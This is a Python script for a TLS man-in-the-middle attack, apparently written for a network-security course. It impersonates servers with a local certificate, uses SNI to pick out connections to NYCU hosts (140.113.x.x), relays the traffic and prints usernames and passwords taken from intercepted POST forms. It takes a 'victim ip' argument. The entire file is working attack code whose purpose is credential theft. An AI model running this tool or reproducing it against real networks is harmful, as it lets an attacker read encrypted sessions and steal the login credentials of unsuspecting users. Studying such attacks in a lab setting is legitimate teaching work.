#!/usr/bin/env python3
import socket
import ssl
import threading
import sys
import urllib.parse
import json

LISTEN_PORT = 8080

CERT_FILE = "../certificates/host.crt"
KEY_FILE = "../certificates/host.key"



def resolve_ip(host):
    try:
        return socket.gethostbyname(host)
    except:
        return None


def is_nycu_ip(ip):
    return ip.startswith("140.113.")


def extract_credentials(headers, body):
    try:
        if "application/x-www-form-urlencoded" not in headers:
            return

        parsed = urllib.parse.parse_qs(body)

        username = parsed.get("id", [""])[0]
        password = parsed.get("pwd", [""])[0]

        if username and password:
            print(f"id: {username}, password: {password}")

    except Exception as e:
        print("[Parse Error]", e)


def forward(source, destination, is_client_to_server=False):
    buffer = b""

    try:
        while True:
            data = source.recv(4096)
            if not data:
                break

            if is_client_to_server:
                buffer += data


                while b"\r\n\r\n" in buffer:
                    header_end = buffer.index(b"\r\n\r\n") + 4
                    header_bytes = buffer[:header_end]

                    headers = header_bytes.decode(errors="ignore")

                    # 找 content length
                    content_length = 0
                    for line in headers.split("\r\n"):
                        if line.lower().startswith("content-length:"):
                            content_length = int(line.split(":")[1].strip())
                            break

                    total_len = header_end + content_length


                    if len(buffer) < total_len:
                        break

                    # 取出完整 request
                    request = buffer[:total_len]
                    buffer = buffer[total_len:]  # 清掉已處理部分

                    # 分 header/body
                    req_text = request.decode(errors="ignore")
                    headers, body = req_text.split("\r\n\r\n", 1)

                    if headers.startswith("POST"):
                        extract_credentials(headers, body)

            destination.sendall(data)

    except Exception:
        pass


def handle_client(client_ssl, victim_ip):
    try:

        target_host = client_ssl.server_hostname

        if not target_host:
            print("[!] No SNI")
            client_ssl.close()
            return


        target_ip = resolve_ip(target_host)

        print(f"TLS Connection Established : [{target_ip}]:443")


        if target_ip is None or not is_nycu_ip(target_ip):
            print("[!] Not NYCU domain, drop")
            client_ssl.close()
            return

        # MITM -> server
        server_sock = socket.create_connection((target_host, 443))
        context = ssl.create_default_context()
        server_ssl = context.wrap_socket(server_sock, server_hostname=target_host)


        t1 = threading.Thread(
	    target=forward,
	    args=(client_ssl, server_ssl, True)   # check password and id
	)

        t2 = threading.Thread(
	    target=forward,
	    args=(server_ssl, client_ssl, False)
	)

	
        t1.start()
        t2.start()
        

    except Exception as e:
        print("[Error]", e)


def main():

    if len(sys.argv) < 2:
        print(f"Usage: sudo {sys.argv[0]} <victim ip> [interface]")
        sys.exit(1)

    victim_ip = sys.argv[1]
    interface = sys.argv[2] if len(sys.argv) >= 3 else "eth0"



    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.bind(("0.0.0.0", LISTEN_PORT))
    sock.listen(5)

    # tls context（MITM server)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(certfile=CERT_FILE, keyfile=KEY_FILE)


    def sni_callback(ssl_sock, server_name, ctx):
        ssl_sock.server_hostname = server_name

    context.set_servername_callback(sni_callback)


    while True:
        client_sock, addr = sock.accept()



        #print("[*] Connection from", addr)

        try:
            # === TLS client -> MITM ===
            client_ssl = context.wrap_socket(client_sock, server_side=True)

            threading.Thread(
                target=handle_client,
                args=(client_ssl, victim_ip)
            ).start()

        except Exception as e:
            print("[TLS Error]", e)


if __name__ == "__main__":
    main()
